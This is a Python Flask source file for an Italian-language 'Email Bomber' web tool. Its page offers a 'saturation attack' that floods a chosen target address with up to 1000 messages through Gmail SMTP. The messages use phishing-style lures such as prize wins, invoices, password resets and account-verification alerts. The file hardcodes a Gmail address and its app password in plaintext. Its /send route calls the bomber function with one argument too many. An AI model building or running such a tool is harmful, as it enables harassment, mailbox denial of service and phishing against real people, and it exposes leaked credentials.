from flask import Flask, request, jsonify
import smtplib
import time
import threading
import random
import os

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'lepxfpermxmjhlfg'

stats = {}

SPAM_MESSAGES = [
    ("Offerta esclusiva!", "Hai vinto un premio! Clicca qui"),
    ("Fattura n." + str(random.randint(1000,9999)), "In allegato la fattura"),
    ("Ordine confermato", "Il tuo ordine e stato confermato"),
    ("La tua password", "Reimposta la password qui"),
    ("Hai una notifica", "Clicca per leggere"),
    ("Promo!", "Sconto 50% solo oggi"),
    ("Alertsicurezza", "Accesso sospetto dal tuo account"),
    ("Newsletter", "Le novita della settimana"),
    ("Concorso", "Partecipa e vinci!"),
    ("Aggiornamento", "Il tuo account necessita verifica"),
]

def send_email(to_email, subject, body):
    try:
        msg = f"From: {MY_EMAIL}\nTo: {to_email}\nSubject: {subject}\n\n{body}"
        with smtplib.SMTP_SSL('smtp.gmail.com', 465) as server:
            server.login(MY_EMAIL, MY_PASSWORD)
            server.sendmail(MY_EMAIL, to_email, msg)
        return True
    except Exception as e:
        print(f"Errore: {e}")
        return False

def bomber(target, count):
    sid = str(random.randint(1000, 9999))
    stats[sid] = {'sent': 0, 'total': count, 'status': 'running'}
    
    for i in range(count):
        subj, msg = random.choice(SPAM_MESSAGES)
        ok = send_email(target, subj, msg)
        if ok:
            stats[sid]['sent'] += 1
        time.sleep(random.uniform(0.5, 1.5))
    
    stats[sid]['status'] = 'done'

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0a0a0a;color:#fff;min-height:100vh;padding:20px}
.h{text-align:center;padding:30px 0}
.h h1{font-size:28px;color:#ff4444}
.h p{color:#666;margin-top:8px}
.c{background:#1a1a1a;border-radius:16px;padding:24px;margin:20px auto;max-width:400px;border:1px solid #333}
label{display:block;font-size:13px;color:#888;margin-bottom:8px}
input,select{width:100%;padding:14px;background:#0a0a0a;border:1px solid #333;border-radius:10px;color:#fff;font-size:16px;margin-bottom:16px}
.btn{width:100%;padding:16px;background:#ff4444;border:none;border-radius:12px;color:#fff;font-size:18px;font-weight:bold;cursor:pointer}
.btn:disabled{opacity:0.5}
.st{display:none;margin-top:20px}
.st.show{display:block}
.bar{width:100%;height:8px;background:#333;border-radius:4px;overflow:hidden;margin-top:10px}
.fill{height:100%;background:#ff4444;transition:width 0.3s;width:0%}
.s{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin-top:15px}
.si{background:#0a0a0a;border-radius:10px;padding:12px;text-align:center}
.si .n{font-size:24px;font-weight:bold;color:#ff4444}
.si .l{font-size:11px;color:#666;margin-top:4px}
</style>
</head>
<body>
<div class="h"><h1>💣 Email Bomber</h1><p>Saturation attack</p></div>
<div class="c">
<label>📧 Email destinatario</label>
<input type="email" id="email" placeholder="target@gmail.com">
<label>🔢 Quantita</label>
<select id="count">
<option value="100">100</option>
<option value="500">500</option>
<option value="1000" selected>1000</option>
</select>
<button class="btn" id="btn" onclick="start()">💣 BOMBARDA</button>
<div class="st" id="st">
<p style="text-align:center;margin-top:15px">Invio in corso...</p>
<div class="bar"><div class="fill" id="fill"></div></div>
<div class="s">
<div class="si"><div class="n" id="sent">0</div><div class="l">Inviate</div></div>
<div class="si"><div class="n" id="total">0</div><div class="l">Totali</div></div>
<div class="si"><div class="n" id="pct">0%</div><div class="l">Completato</div></div>
</div>
</div>
</div>
<script>
var sid=null;
function start(){
var e=document.getElementById('email').value;
var c=document.getElementById('count').value;
if(!e)return alert('Inserisci email');
document.getElementById('btn').disabled=true;
document.getElementById('st').classList.add('show');
fetch('/send',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:e,count:c})}).then(function(r){return r.json()}).then(function(d){sid=d.id;poll();});
}
function poll(){
if(!sid)return;
fetch('/status?id='+sid).then(function(r){return r.json()}).then(function(d){
document.getElementById('sent').textContent=d.sent;
document.getElementById('total').textContent=d.total;
var p=Math.round(d.sent/d.total*100);
document.getElementById('pct').textContent=p+'%';
document.getElementById('fill').style.width=p+'%';
if(d.status==='running')setTimeout(poll,2000);
else{alert('Completato! '+d.sent+' email inviate');document.getElementById('btn').disabled=false;}
});
}
</script>
</body>
</html>'''

@app.route('/send', methods=['POST'])
def send():
    d = request.json
    target = d.get('email', '')
    count = int(d.get('count', 1000))
    sid = str(random.randint(1000, 9999))
    stats[sid] = {'sent': 0, 'total': count, 'status': 'running'}
    t = threading.Thread(target=bomber, args=(target, count, sid))
    t.daemon = True
    t.start()
    return jsonify({'id': sid})

@app.route('/status')
def status():
    sid = request.args.get('id', '')
    s = stats.get(sid, {'sent': 0, 'total': 0, 'status': 'not_found'})
    return jsonify(s)

@app.route('/test')
def test():
    ok = send_email(MY_EMAIL, 'Test Bomber', 'Se leggi questa email funziona!')
    return jsonify({'ok': ok, 'email': MY_EMAIL})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)